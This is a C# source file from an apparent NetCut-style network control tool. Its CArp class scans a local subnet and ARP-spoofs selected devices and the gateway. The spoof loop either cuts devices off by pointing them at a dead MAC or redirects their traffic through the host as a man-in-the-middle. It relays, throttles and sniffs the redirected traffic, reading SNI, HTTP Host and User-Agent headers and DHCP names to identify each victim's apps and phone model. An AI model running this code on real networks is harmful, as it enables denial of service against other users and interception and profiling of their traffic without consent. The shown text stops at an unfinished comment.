using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Net;
using System.Net.NetworkInformation;
using System.Threading;
using NetControl.Throttling;
using SharpPcap;
using SharpPcap.LibPcap;

namespace NetControl
{
    public class CArp : IDisposable
    {
        private volatile bool _isListeningArp;
        private volatile bool _isSpoofing;
        private volatile bool _isDiscovering;
        private volatile bool _isMonitoringTraffic;

        private readonly object _pcapSendLock = new();
        private readonly HashSet<IPAddress> _activeSpoofedIps = new();
        private IBandwidthThrottler _bandwidthThrottler;

        public IBandwidthThrottler BandwidthThrottler => _bandwidthThrottler;

        private PcList _pcList;
        private LibPcapLiveDevice _device;
        private LibPcapLiveDevice _trafficDevice;

        private Thread _arpListenerThread;
        private Thread _spoofingThread;
        private Thread _discoveringThread;
        private Thread _trafficMonitorThread;

        public byte[] LocalIp;
        public byte[] LocalMac;
        public byte[] RouterIp;
        public byte[] RouterMac;
        public byte[] BroadcastMac;

        /// <summary>Subnet mask detected from the interface (null if undetermined).</summary>
        public byte[] SubnetMask;

        /// <summary>Indicates whether the gateway was inferred (fallback) instead of detected.</summary>
        public bool IsGatewayInferred { get; private set; }

        /// <summary>Triggered when the underlying physical interface is disconnected or drops connectivity.</summary>
        public event Action<string> OnInterfaceDisconnected;

        private long _lastNetworkChangeTimestamp = 0;

        public CArp(LibPcapLiveDevice nic, PcList pcList)
        {
            _pcList = pcList;
            _device = nic;

            if (!_device.Opened)
            {
                _device.Open(DeviceModes.Promiscuous, 1000);
            }

            LocalMac = _device.MacAddress.GetAddressBytes();

            // Detect IPv4 gateway
            foreach (var addr in _device.Interface.GatewayAddresses)
            {
                if (addr.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                {
                    RouterIp = addr.GetAddressBytes();
                    break;
                }
            }

            // Detect local IP and subnet mask
            foreach (var addr in _device.Addresses)
            {
                if (addr.Addr.ipAddress != null &&
                    addr.Addr.ipAddress.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                {
                    LocalIp = addr.Addr.ipAddress.GetAddressBytes();

                    if (addr.Netmask.ipAddress != null)
                    {
                        SubnetMask = addr.Netmask.ipAddress.GetAddressBytes();
                    }
                    break;
                }
            }

            // Fallback: assume /24 if mask not detected
            if (SubnetMask == null)
            {
                SubnetMask = new byte[] { 255, 255, 255, 0 };
                Console.WriteLine("[WARN] Subnet mask not detected, defaulting to /24.");
            }

            // Fallback: infer gateway as first host in range if not detected
            if (RouterIp == null && LocalIp != null)
            {
                byte[] networkAddr = GetNetworkAddress(LocalIp, SubnetMask);
                byte[] inferred = new byte[4];
                Array.Copy(networkAddr, inferred, 4);
                IncrementIP(inferred);
                RouterIp = inferred;
                IsGatewayInferred = true;
                Console.WriteLine($"[WARN] Gateway not detected, inferred as {new IPAddress(RouterIp)}");
            }

            BroadcastMac = new byte[] { 255, 255, 255, 255, 255, 255 };

            // Explicitly register local PC in device list (IsLocalPc = true)
            if (LocalIp != null && LocalMac != null)
            {
                PC localPc = new PC
                {
                    Ip = new IPAddress(LocalIp),
                    Mac = new PhysicalAddress(LocalMac),
                    IsLocalPc = true,
                    Name = Environment.MachineName,
                    Hostname = Environment.MachineName,
                    DeviceCategory = DeviceType.Desktop,
                    Vendor = OuiDatabase.Lookup(LocalMac) ?? "Host Lokal"
                };
                _pcList.AddDevice(localPc);
            }

            // Initialize cross-platform bandwidth throttler
            try
            {
                string ifaceName = _device.Interface?.Name ?? string.Empty;
                _bandwidthThrottler = BandwidthThrottlerFactory.Create(ifaceName);
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[THROTTLE INIT ERROR] {ex.Message}");
            }

            // Observe per-device bandwidth limit and redirect updates
            _pcList.SetOnDeviceAdded(OnDeviceAddedForThrottling);

            // Subscribe to network interface state changes
            try
            {
                NetworkChange.NetworkAvailabilityChanged += OnNetworkAvailabilityChanged;
                NetworkChange.NetworkAddressChanged += OnNetworkAddressChanged;
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[NETWORK CHANGE INIT ERROR] {ex.Message}");
            }
        }

        private void OnDeviceAddedForThrottling(PC pc)
        {
            if (pc == null) return;
            pc.PropertyChanged += (s, e) =>
            {
                if (e.PropertyName == nameof(PC.BandwidthLimitKb) ||
                    e.PropertyName == nameof(PC.Redirect) ||
                    e.PropertyName == nameof(PC.Block))
                {
                    if (s is PC target)
                    {
                        UpdateDeviceBandwidthLimit(target);
                    }
                }
            };
        }

        public void UpdateDeviceBandwidthLimit(PC target)
        {
            if (_bandwidthThrottler == null || target == null || target.Ip == null) return;

            if (_isSpoofing && target.Redirect && target.CanControl)
            {
                if (target.BandwidthLimitKb > 0)
                {
                    _bandwidthThrottler.SetLimit(target.Ip, target.BandwidthLimitKb);
                }
                else
                {
                    _bandwidthThrottler.RemoveLimit(target.Ip);
                }
            }
            else
            {
                _bandwidthThrottler.RemoveLimit(target.Ip);
            }
        }

        /// <summary>
        /// Sends a raw packet serialized under _pcapSendLock to ensure thread-safety on LibPcapLiveDevice.
        /// </summary>
        public void SendPacketLocked(byte[] packet)
        {
            if (packet == null || _device == null || !_device.Opened) return;
            lock (_pcapSendLock)
            {
                try
                {
                    _device.SendPacket(packet);
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"[PCAP SEND ERROR] {ex.Message}");
                }
            }
        }

        // ──────────────────────────────────────────────
        //  ARP Listener
        // ──────────────────────────────────────────────

        public void StartArpListener()
        {
            if (!_isListeningArp)
            {
                _isListeningArp = true;
                _arpListenerThread = new Thread(ArpListenerLoop) { IsBackground = true };
                _arpListenerThread.Start();
            }
        }

        public void StopArpListener()
        {
            if (_isListeningArp)
            {
                _isListeningArp = false;
                _arpListenerThread?.Join(TimeSpan.FromSeconds(3));
                _arpListenerThread = null;
                Console.WriteLine("[INFO] ARP Listener stopped.");
            }
        }

        private void ArpListenerLoop()
        {
            try
            {
                _device.Filter = "arp";
                while (_isListeningArp)
                {
                    PacketCapture pCapture;
                    var status = _device.GetNextPacket(out pCapture);
                    if (status != GetPacketStatus.PacketRead) continue;

                    var rawPacket = pCapture.GetPacket()?.Data;
                    if (rawPacket == null || rawPacket.Length < 42) continue;

                    byte[] srcMac = new byte[6];
                    Array.Copy(rawPacket, 6, srcMac, 0, 6);
                    if (Tools.AreValuesEqual(srcMac, LocalMac)) continue;

                    // Learn from both ARP Request (1) and ARP Reply (2)
                    if (rawPacket[21] == 1 || rawPacket[21] == 2)
                    {
                        byte[] senderIp = new byte[4];
                        byte[] senderMac = new byte[6];
                        Array.Copy(rawPacket, 22, senderMac, 0, 6);
                        Array.Copy(rawPacket, 28, senderIp, 0, 4);

                        bool isGateway = Tools.AreValuesEqual(senderIp, RouterIp);
                        if (isGateway && (RouterMac == null || !Tools.AreValuesEqual(RouterMac, senderMac)))
                        {
                            RouterMac = senderMac;
                        }

                        bool isLocal = Tools.AreValuesEqual(senderIp, LocalIp);

                        PC newPc = new PC
                        {
                            Ip = new IPAddress(senderIp),
                            Mac = new PhysicalAddress(senderMac),
                            IsGateway = isGateway,
                            IsLocalPc = isLocal
                        };

                        if (_pcList.AddDevice(newPc))
                        {
                            Console.WriteLine($"[DETECTED] IP: {newPc.Ip} MAC: {newPc.Mac} {(isGateway ? "(Gateway)" : "")}");
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                if (_isListeningArp)
                {
                    Console.WriteLine($"[ARP LISTENER ERROR] {ex.Message}");
                }
            }
        }

        // ──────────────────────────────────────────────
        //  ARP Discovery (Subnet-aware)
        // ──────────────────────────────────────────────

        public void StartArpDiscovery()
        {
            if (!_isDiscovering)
            {
                _isDiscovering = true;
                _discoveringThread = new Thread(DiscoveryLoop) { IsBackground = true };
                _discoveringThread.Start();
            }
        }

        public void StopDiscovery()
        {
            if (_isDiscovering)
            {
                _isDiscovering = false;
                _discoveringThread?.Join(TimeSpan.FromSeconds(3));
                _discoveringThread = null;
                Console.WriteLine("[INFO] Discovery stopped.");
            }
        }

        private void DiscoveryLoop()
        {
            try
            {
                // Discover gateway first (3 attempts)
                if (RouterIp != null)
                {
                    for (int k = 0; k < 3 && _isDiscovering; k++)
                    {
                        SendArpRequest(new IPAddress(RouterIp));
                        Thread.Sleep(50);
                    }
                }

                // Calculate network range based on real subnet mask
                byte[] networkAddr = GetNetworkAddress(LocalIp, SubnetMask);
                byte[] broadcastAddr = GetBroadcastAddress(LocalIp, SubnetMask);
                uint networkUint = BytesToUint(networkAddr);
                uint broadcastUint = BytesToUint(broadcastAddr);

                uint totalHosts = broadcastUint > networkUint ? broadcastUint - networkUint - 1 : 0;
                uint maxHosts = Math.Min(totalHosts, 1024);

                Console.WriteLine($"[DISCOVERY] Network: {new IPAddress(networkAddr)} " +
                                  $"Broadcast: {new IPAddress(broadcastAddr)} " +
                                  $"Hosts to scan: {maxHosts}/{totalHosts}");

                for (uint offset = 1; offset <= maxHosts && _isDiscovering; offset++)
                {
                    uint targetUint = networkUint + offset;
                    byte[] targetBytes = UintToBytes(targetUint);

                    if (Tools.AreValuesEqual(targetBytes, LocalIp)) continue;
                    if (RouterIp != null && Tools.AreValuesEqual(targetBytes, RouterIp)) continue;

                    IPAddress target = new IPAddress(targetBytes);
                    SendArpRequest(target);
                    Thread.Sleep(5);
                }
            }
            catch (Exception ex)
            {
                if (_isDiscovering)
                {
                    Console.WriteLine($"[DISCOVERY ERROR] {ex.Message}");
                }
            }
            finally
            {
                _isDiscovering = false;
            }
        }

        // ──────────────────────────────────────────────
        //  ARP Spoofing
        // ──────────────────────────────────────────────

        public void StartSpoofing()
        {
            if (!_isSpoofing)
            {
                if (RouterMac == null)
                {
                    Console.WriteLine("[ERROR] Router MAC not found.");
                    return;
                }
                _isSpoofing = true;
                _spoofingThread = new Thread(SpoofLoop) { IsBackground = true };
                _spoofingThread.Start();
                Console.WriteLine(">>> ARP SPOOF STARTED <<<");
            }
        }

        public void StopSpoofing()
        {
            if (_isSpoofing)
            {
                _isSpoofing = false;
                _spoofingThread?.Join(TimeSpan.FromSeconds(5));
                _spoofingThread = null;
                _bandwidthThrottler?.ResetAll();
                Console.WriteLine(">>> ARP SPOOF STOPPED <<<");
            }
        }

        private void SpoofLoop()
        {
            // Dead MAC used to block devices — packets sent here go nowhere
            byte[] deadMac = new byte[] { 0x00, 0x00, 0x00, 0x00, 0x00, 0x01 };

            try
            {
                while (_isSpoofing)
                {
                    IReadOnlyList<PC> snapshot = _pcList.Devices;
                    HashSet<IPAddress> currentSpoofedThisCycle = new();

                    for (int i = 0; i < snapshot.Count; i++)
                    {
                        if (!_isSpoofing) break;
                        PC target = snapshot[i];

                        if (target.IsLocalPc || target.IsGateway || target.Mac == null || target.Ip == null) continue;

                        if (target.Block)
                        {
                            currentSpoofedThisCycle.Add(target.Ip);
                            _bandwidthThrottler?.RemoveLimit(target.Ip);

                            // BLOCK: Tell the device the gateway is at a dead MAC
                            SendArpReply(target.Mac.GetAddressBytes(), target.Ip.GetAddressBytes(),
                                        deadMac, RouterIp);
                            // Also tell the router this device is at a dead MAC
                            SendArpReply(RouterMac, RouterIp,
                                        deadMac, target.Ip.GetAddressBytes());
                        }
                        else if (target.Redirect)
                        {
                            currentSpoofedThisCycle.Add(target.Ip);

                            if (target.BandwidthLimitKb > 0)
                            {
                                _bandwidthThrottler?.SetLimit(target.Ip, target.BandwidthLimitKb);
                            }
                            else
                            {
                                _bandwidthThrottler?.RemoveLimit(target.Ip);
                            }

                            // REDIRECT: Route traffic through us (MITM)
                            SendArpReply(target.Mac.GetAddressBytes(), target.Ip.GetAddressBytes(),
                                        LocalMac, RouterIp);
                            SendArpReply(RouterMac, RouterIp,
                                        LocalMac, target.Ip.GetAddressBytes());
                        }
                    }

                    // Check for devices that had Block/Redirect unchecked and restore them immediately
                    lock (_activeSpoofedIps)
                    {
                        foreach (var prevIp in _activeSpoofedIps)
                        {
                            if (!currentSpoofedThisCycle.Contains(prevIp))
                            {
                                _bandwidthThrottler?.RemoveLimit(prevIp);
                                PC unpoisonTarget = _pcList.GetDeviceByIp(prevIp);
                                if (unpoisonTarget != null)
                                {
                                    SendRestoreForDevice(unpoisonTarget);
                                }
                            }
                        }
                        _activeSpoofedIps.Clear();
                        foreach (var ip in currentSpoofedThisCycle)
                        {
                            _activeSpoofedIps.Add(ip);
                        }
                    }

                    // Sleep cooperatively in short slices for fast shutdown
                    for (int s = 0; s < 20 && _isSpoofing; s++)
                    {
                        Thread.Sleep(100);
                    }
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[SPOOF ERROR] {ex.Message}");
            }
            finally
            {
                RestoreArpTables();
            }
        }

        /// <summary>
        /// Sends immediate ARP replies to restore the real gateway and device MAC for an unpoisoned device.
        /// </summary>
        public void SendRestoreForDevice(PC target)
        {
            if (target == null || target.Mac == null || target.Ip == null || RouterMac == null || RouterIp == null) return;
            byte[] targetMac = target.Mac.GetAddressBytes();
            byte[] targetIp = target.Ip.GetAddressBytes();

            for (int k = 0; k < 3; k++)
            {
                SendArpReply(targetMac, targetIp, RouterMac, RouterIp);
                SendArpReply(RouterMac, RouterIp, targetMac, targetIp);
            }
            Console.WriteLine($"[RESTORED] Instant ARP restore sent for {target.Ip} ({target.Mac})");
        }

        /// <summary>
        /// Sends correct ARP replies to restore the real gateway MAC on all devices.
        /// Called when spoofing stops to cleanly restore the network.
        /// </summary>
        private void RestoreArpTables()
        {
            if (RouterMac == null || RouterIp == null) return;

            IReadOnlyList<PC> snapshot = _pcList.Devices;
            for (int attempt = 0; attempt < 3; attempt++)
            {
                foreach (PC target in snapshot)
                {
                    if (target.IsLocalPc || target.IsGateway || target.Mac == null || target.Ip == null) continue;

                    // Tell device the real gateway MAC
                    SendArpReply(target.Mac.GetAddressBytes(), target.Ip.GetAddressBytes(),
                                RouterMac, RouterIp);
                    // Tell router the real device MAC
                    SendArpReply(RouterMac, RouterIp,
                                target.Mac.GetAddressBytes(), target.Ip.GetAddressBytes());
                }
                Thread.Sleep(100);
            }

            lock (_activeSpoofedIps)
            {
                _activeSpoofedIps.Clear();
            }

            _bandwidthThrottler?.ResetAll();
            Console.WriteLine("[INFO] ARP tables and bandwidth limits restored.");
        }

        // ──────────────────────────────────────────────
        //  Traffic Monitor
        // ──────────────────────────────────────────────

        /// <summary>
        /// Starts a background thread that captures IP traffic and updates
        /// byte counters per detected device in 1-second cycles.
        /// </summary>
        public void StartTrafficMonitor()
        {
            if (!_isMonitoringTraffic)
            {
                try
                {
                    // Open a SEPARATE device handle to avoid filter conflicts
                    _trafficDevice = new LibPcapLiveDevice(_device.Interface);
                    _trafficDevice.Open(DeviceModes.Promiscuous, 100);
                    _trafficDevice.Filter = "ip"; // Only IP packets

                    _isMonitoringTraffic = true;
                    _trafficMonitorThread = new Thread(TrafficMonitorLoop) { IsBackground = true };
                    _trafficMonitorThread.Start();
                    Console.WriteLine("[INFO] Traffic monitor started (separate handle).");
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"[TRAFFIC] Failed to start monitor: {ex.Message}");
                    _isMonitoringTraffic = false;
                }
            }
        }

        public void StopTrafficMonitor()
        {
            if (_isMonitoringTraffic)
            {
                _isMonitoringTraffic = false;
                _trafficMonitorThread?.Join(TimeSpan.FromSeconds(3));
                _trafficMonitorThread = null;

                try { _trafficDevice?.Close(); } catch { }
                _trafficDevice = null;

                Console.WriteLine("[INFO] Traffic monitor stopped.");
            }
        }

        private const double TrafficEmaAlpha = 0.65;

        private void TrafficMonitorLoop()
        {
            while (_isMonitoringTraffic)
            {
                try
                {
                    IReadOnlyList<PC> snapshot = _pcList.Devices;
                    if (snapshot.Count == 0)
                    {
                        Thread.Sleep(500);
                        continue;
                    }

                    // Reset accumulators for this cycle and build fast O(1) integer IP map
                    var ipToPc = new Dictionary<uint, PC>();
                    foreach (PC pc in snapshot)
                    {
                        pc.ResetByteAccumulators();
                        if (pc.Ip != null)
                        {
                            byte[] ipBytes = pc.Ip.GetAddressBytes();
                            if (ipBytes.Length == 4)
                            {
                                uint key = (uint)((ipBytes[0] << 24) | (ipBytes[1] << 16) | (ipBytes[2] << 8) | ipBytes[3]);
                                ipToPc[key] = pc;
                            }
                        }
                    }

                    // Capture using high-precision Stopwatch timing (1000 ms target window)
                    long startTicks = Stopwatch.GetTimestamp();
                    while (_isMonitoringTraffic && Stopwatch.GetElapsedTime(startTicks).TotalMilliseconds < 1000)
                    {
                        PacketCapture pCapture;
                        var status = _trafficDevice.GetNextPacket(out pCapture);
                        if (status != GetPacketStatus.PacketRead) continue;

                        var raw = pCapture.GetPacket()?.Data;
                        if (raw == null || raw.Length < 34) continue;

                        // Check for IPv4 packet (EtherType 0x0800)
                        if (raw[12] != 0x08 || raw[13] != 0x00) continue;

                        uint srcIpUint = (uint)((raw[26] << 24) | (raw[27] << 16) | (raw[28] << 8) | raw[29]);
                        uint dstIpUint = (uint)((raw[30] << 24) | (raw[31] << 16) | (raw[32] << 8) | raw[33]);

                        // TCP/UDP port pair, for per-endpoint detail. Fragments other than the first
                        // carry no ports — they are skipped rather than misread.
                        int srcPort = 0, dstPort = 0;
                        int ihl = (raw[14] & 0x0F) * 4;
                        bool isFirstFragment = (raw[20] & 0x1F) == 0 && raw[21] == 0;
                        if (isFirstFragment && raw.Length >= 14 + ihl + 4)
                        {
                            int l4 = 14 + ihl;
                            srcPort = (raw[l4] << 8) | raw[l4 + 1];
                            dstPort = (raw[l4 + 2] << 8) | raw[l4 + 3];
                        }

                        int packetSize = raw.Length;

                        // Fast O(1) matching by integer IP
                        // srcIp matches -> device sent this packet (Egress / Upload)
                        if (ipToPc.TryGetValue(srcIpUint, out var srcPc))
                        {
                            srcPc.AddBytesSent(packetSize);
                        }
                        // dstIp matches -> device received this packet (Ingress / Download)
                        if (ipToPc.TryGetValue(dstIpUint, out var dstPc))
                        {
                            dstPc.AddBytesReceived(packetSize);
                        }

                        // Record which endpoint each side is talking to, plus the protocol, so the UI
                        // can filter TCP/UDP/ICMP/HTTP/HTTPS the way a packet analyser does. On TCP the
                        // SNI / Host header also names the app, so a row reads "TikTok", not an IP.
                        int ipProtocol = raw[23];
                        string app = null, appSource = null;
                        if (ipProtocol == 6)
                        {
                            // One parse feeds both: the app/site shown for the endpoint, and the make of the
                            // handset behind it — its own cloud traffic is what names the vendor.
                            string host = Monitoring.SniffHost(raw, ihl, srcPort, dstPort);
                            if (host != null)
                            {
                                app = Monitoring.AppNameOf(host) ?? host;
                                appSource = dstPort == 443 || srcPort == 443 ? "SNI" : "Host";
                                LearnBrandFromFlow(host, srcPc);
                            }
                        }

                        // A phone answers none of the name probes, so its own name and model are read
                        // from the two packets it does send in the clear: DHCP and plain HTTP.
                        if (ipProtocol == 17 && (srcPort == 68 || dstPort == 68))
                        {
                            LearnNameFromDhcp(raw, ihl, srcPort, srcPc);
                        }
                        else if (ipProtocol == 6 && (dstPort == 80 || dstPort == 8080))
                        {
                            LearnModelFromHttp(raw, ihl, srcPc);
                        }

                        if (srcPc != null)
                        {
                            Monitoring.RecordPeer(srcPc.Peers, DestIpString(raw), dstPort, packetSize, ipProtocol, app, appSource);
                        }
                        if (dstPc != null)
                        {
                            Monitoring.RecordPeer(dstPc.Peers, SrcIpString(raw), srcPort, packetSize, ipProtocol, app, appSource);
                        }

                        // Windows has no usable IP forwarding, so relay intercepted frames here.
                        if (_isSpoofing && OperatingSystem.IsWindows())
                        {
                            ForwardInterceptedPacket(raw, srcPc, dstPc);
                        }
                    }

                    // Compute exact elapsed duration for rate calculation
                    double elapsedSeconds = Stopwatch.GetElapsedTime(startTicks).TotalSeconds;
                    if (elapsedSeconds <= 0.001) elapsedSeconds = 1.0;

                    // Update smoothed transfer rates per device
                    foreach (PC pc in snapshot)
                    {
                        long rxBytes = pc.BytesReceived;
                        long txBytes = pc.BytesSent;

                        double measuredDownKbps = (rxBytes / 1024.0) / elapsedSeconds;
                        double measuredUpKbps = (txBytes / 1024.0) / elapsedSeconds;

                        double prevDown = pc.DownloadSpeedKbps;
                        double prevUp = pc.UploadSpeedKbps;

                        // Apply Exponential Moving Average (EMA) with alpha = 0.65
                        // When no bytes transferred in this cycle, smoothly decay to 0 KB/s
                        double smoothedDown;
                        if (rxBytes == 0)
                        {
                            smoothedDown = (1.0 - TrafficEmaAlpha) * prevDown;
                            if (smoothedDown < 0.1) smoothedDown = 0.0;
                        }
                        else
                        {
                            smoothedDown = (TrafficEmaAlpha * measuredDownKbps) + ((1.0 - TrafficEmaAlpha) * prevDown);
                        }

                        double smoothedUp;
                        if (txBytes == 0)
                        {
                            smoothedUp = (1.0 - TrafficEmaAlpha) * prevUp;
                            if (smoothedUp < 0.1) smoothedUp = 0.0;
                        }
                        else
                        {
                            smoothedUp = (TrafficEmaAlpha * measuredUpKbps) + ((1.0 - TrafficEmaAlpha) * prevUp);
                        }

                        pc.History.Add(smoothedDown, smoothedUp);

                        if (rxBytes > 0 || txBytes > 0)
                        {
                            pc.TimeSinceLastArp = DateTime.Now;
                        }
                        else
                        {
                            // No traffic this cycle: just let the age label tick down.
                            pc.RefreshLastSeenDisplay();
                        }

                        pc.UpdateTransferRates(smoothedDown, smoothedUp);
                    }

                    PruneStaleDevices(snapshot);
                }
                catch (Exception ex)
                {
                    if (_isMonitoringTraffic)
                    {
                        Console.WriteLine($"[TRAFFIC ERROR] {ex.Message}");
                        Thread.Sleep(500);
                    }
                }
            }
        }

        /// <summary>Devices silent (no ARP heard, no IP traffic seen) for this long are dropped.</summary>
        private static readonly TimeSpan StaleDeviceTimeout = TimeSpan.FromSeconds(120);

        /// <summary>
        /// Drops devices that stopped answering ARP and stopped passing traffic, so the list shows
        /// who is actually connected. Skipped while spoofing: a poisoned device has no reason to
        /// ARP anymore, and removing it mid-redirect would strand its traffic.
        /// </summary>
        private void PruneStaleDevices(IReadOnlyList<PC> snapshot)
        {
            if (_isSpoofing) return;

            DateTime cutoff = DateTime.Now - StaleDeviceTimeout;
            for (int i = 0; i < snapshot.Count; i++)
            {
                PC pc = snapshot[i];
                if (pc.IsGateway || pc.IsLocalPc) continue;
                if (pc.TimeSinceLastArp < cutoff)
                {
                    _pcList.RemoveDevice(pc);
                }
            }
        }

        // ──────────────────────────────────────────────
        //  Device naming from the wire (phone names)
        // ──────────────────────────────────────────────

        /// <summary>
        /// Learns the device's own name from its DHCP request. That request comes from 0.0.0.0 while the
        /// lease is still new, so the device is matched by the frame's source MAC, not by address.
        /// </summary>
        private void LearnNameFromDhcp(byte[] raw, int ihl, int srcPort, PC srcPc)
        {
            if (srcPort != 68 || _pcList == null) return;                  // only the client's own request

            int payload = 14 + ihl + 8;                                    // Ethernet + IP + UDP
            if (payload >= raw.Length) return;

            if (!Monitoring.TryParseDhcpClient(raw, payload, raw.Length - payload, out string hostname, out string vendorClass)) return;

            PC device = srcPc ?? _pcList.GetDeviceByMac(SrcMac(raw));
            if (device == null) return;

            if (!string.IsNullOrEmpty(hostname)) device.DhcpHostname = hostname;
            if (!string.IsNullOrEmpty(vendorClass))
            {
                device.DhcpVendorClass = vendorClass;
                if (device.DeviceCategory == DeviceType.Unknown)
                {
                    device.DeviceCategory = DeviceIdentifierService.TypeFromDhcpVendor(vendorClass);
                }
            }
        }

        private static byte[] SrcMac(byte[] raw) => new[] { raw[6], raw[7], raw[8], raw[9], raw[10], raw[11] };

        /// <summary>
        /// Make of the phone behind a flow, from the vendor cloud it calls. A handset with a randomized
        /// MAC and a generic DHCP name still names its maker here — that is what turns "Acak F6:1E:…"
        /// into "Ponsel Xiaomi". The category is left alone: the same clouds belong to laptops too.
        /// </summary>
        private static void LearnBrandFromFlow(string host, PC srcPc)
        {
            if (srcPc == null || !string.IsNullOrEmpty(srcPc.BrandHint)) return;

            string brand = Monitoring.BrandOfHost(host);
            if (!string.IsNullOrEmpty(brand)) srcPc.BrandHint = brand;
        }

        /// <summary>Learns the model from a plain-HTTP request the device sent (User-Agent on port 80).</summary>
        private static void LearnModelFromHttp(byte[] raw, int ihl, PC srcPc)
        {
            if (srcPc == null) return;

            int l4 = 14 + ihl;
            if (l4 + 20 > raw.Length) return;

            int tcpHeaderLength = (raw[l4 + 12] >> 4) * 4;
            if (tcpHeaderLength < 20) return;

            int payload = l4 + tcpHeaderLength;
            if (payload >= raw.Length) return;

            string model = Monitoring.TryParseUserAgent(raw, payload, raw.Length - payload);
            if (string.IsNullOrEmpty(model)) return;

            srcPc.ModelHint = model;
            if (srcPc.DeviceCategory == DeviceType.Unknown)
            {
                // Only phones and tablets carry a model token in their User-Agent.
                srcPc.DeviceCategory = model == "iPad" ? DeviceType.Tablet : DeviceType.Mobile;
            }
        }

        // ──────────────────────────────────────────────
        //  Windows user-space relay (MITM forwarding)
        // ──────────────────────────────────────────────

        /// <summary>
        /// Relays the frames of ARP-redirected devices on Windows, where the IP stack does not
        /// forward for us (IPEnableRouter needs a reboot), and pushes every relayed frame through
        /// the token bucket — this is what makes the KB/s limit real on Windows.
        /// shortcut: Windows-only relay, no TTL decrement; move to a kernel/NDIS forwarder if you
        /// need router-grade semantics.
        /// </summary>
        private void ForwardInterceptedPacket(byte[] raw, PC srcPc, PC dstPc)
        {
            if (RouterMac == null || LocalMac == null) return;

            // Loop guard: every frame we re-inject carries our own source MAC, so anything captured
            // with that MAC is our own egress and must never be relayed a second time.
            if (IsOwnEgress(raw, LocalMac)) return;

            // Broadcast/multicast belong to everyone (DHCP renewals, discovery) — rewriting them to
            // a unicast destination would break the victim, so they pass through untouched.
            if (raw[30] == 255 && raw[31] == 255 && raw[32] == 255 && raw[33] == 255) return;
            if (raw[30] >= 224 && raw[30] <= 239) return;

            PC device;
            bool towardGateway;

            if (srcPc != null && srcPc.Redirect && srcPc.CanControl && srcPc.Mac != null)
            {
                device = srcPc;      // victim → outside
                towardGateway = true;
            }
            else if (dstPc != null && dstPc.Redirect && dstPc.CanControl && dstPc.Mac != null)
            {
                device = dstPc;      // outside → victim
                towardGateway = false;
            }
            else
            {
                return;
            }

            if (_bandwidthThrottler is TokenBucketThrottler bucket &&
                !bucket.AllowPacket(device.Ip, raw.Length))
            {
                return;
            }

            byte[] frame = (byte[])raw.Clone();
            // Source MAC stays ours in both directions — that is exactly what our ARP replies
            // promised the victim and the gateway, so the relay looks transparent to them.
            Array.Copy(LocalMac, 0, frame, 6, 6);
            Array.Copy(towardGateway ? RouterMac : device.Mac.GetAddressBytes(), 0, frame, 0, 6);

            SendPacketLocked(frame);
        }

        private static string SrcIpString(byte[] raw) => $"{raw[26]}.{raw[27]}.{raw[28]}.{raw[29]}";
        private static string DestIpString(byte[] raw) => $"{raw[30]}.{raw[31]}.{raw[32]}.{raw[33]}";

        /// <summary>
        /// True when the captured frame's source MAC is ours, i.e. it is our own relayed egress
        /// (or too short to trust) and must not be relayed again — that would loop forever.
        /// </summary>
        public static bool IsOwnEgress(byte[] frame, byte[] localMac)
        {
            if (frame == null || localMac == null || frame.Length < 12) return true;
            for (int i = 0; i < 6; i++)
            {
                if (frame[6 + i] != localMac[i]) return false;
            }
            return true;
        }

        private static string FormatSpeed(double kbs) => PC.FormatSpeed(kbs);

        // ──────────────────────────────────────────────
        //  ARP Packet Construction
        // ──────────────────────────────────────────────

        public void SendArpRequest(IPAddress targetIp)
        {
            if (targetIp == null || LocalMac == null || LocalIp == null) return;
            byte[] packet = BuildArpPacket(
                BroadcastMac, LocalMac, 1,
                LocalMac, LocalIp,
                new byte[6], targetIp.GetAddressBytes()
            );
            SendPacketLocked(packet);
        }

        public void SendArpReply(byte[] destMac, byte[] destIp, byte[] srcMac, byte[] srcIp)
        {
            if (destMac == null || destIp == null || srcMac == null || srcIp == null || LocalMac == null) return;
            byte[] packet = BuildArpPacket(
                destMac, LocalMac, 2,
                srcMac, srcIp,
                destMac, destIp
            );
            SendPacketLocked(packet);
        }

        public byte[] BuildArpPacket(byte[] destMac, byte[] srcMac, short arpType,
            byte[] arpSrcMac, byte[] arpSrcIp, byte[] arpDestMac, byte[] arpDestIp)
        {
            byte[] packet = new byte[42];
            Array.Copy(destMac, 0, packet, 0, 6);
            Array.Copy(srcMac, 0, packet, 6, 6);
            packet[12] = 8; packet[13] = 6;    // EtherType: ARP
            packet[14] = 0; packet[15] = 1;    // Hardware: Ethernet
            packet[16] = 8; packet[17] = 0;    // Protocol: IPv4
            packet[18] = 6; packet[19] = 4;    // HW size: 6, Proto size: 4
            packet[20] = 0; packet[21] = (byte)arpType;
            Array.Copy(arpSrcMac, 0, packet, 22, 6);
            Array.Copy(arpSrcIp, 0, packet, 28, 4);
            Array.Copy(arpDestMac, 0, packet, 32, 6);
            Array.Copy(arpDestIp, 0, packet, 38, 4);
            return packet;
        }

        // ──────────────────────────────────────────────
        //  Subnet Utilities (Cross-platform)
        // ──────────────────────────────────────────────

        /// <summary>Calculates network address: IP AND Mask.</summary>
        public static byte[] GetNetworkAddress(byte[] ip, byte[] mask)
        {
            byte[] result = new byte[4];
            for (int i = 0; i < 4; i++)
                result[i] = (byte)(ip[i] & mask[i]);
            return result;
        }

        /// <summary>Calculates broadcast address: IP OR ~Mask.</summary>
        public static byte[] GetBroadcastAddress(byte[] ip, byte[] mask)
        {
            byte[] result = new byte[4];
            for (int i = 0; i < 4; i++)
                result[i] = (byte)(ip[i] | ~mask[i]);
            return result;
        }

        private static uint BytesToUint(byte[] bytes)
        {
            return (uint)(bytes[0] << 24 | bytes[1] << 16 | bytes[2] << 8 | bytes[3]);
        }

        private static byte[] UintToBytes(uint value)
        {
            return new byte[]
            {
                (byte)(value >> 24),
                (byte)(value >> 16),
                (byte)(value >> 8),
                (byte)value
            };
        }

        private static void IncrementIP(byte[] ip)
        {
            for (int i = 3; i >= 0; i--)
            {
                if (ip[i] < 255) { ip[i]++; return; }
                ip[i] = 0;
            }
        }

        public void ClearDeviceList()
        {
            _pcList?.Clear();
        }

        /// <summary>
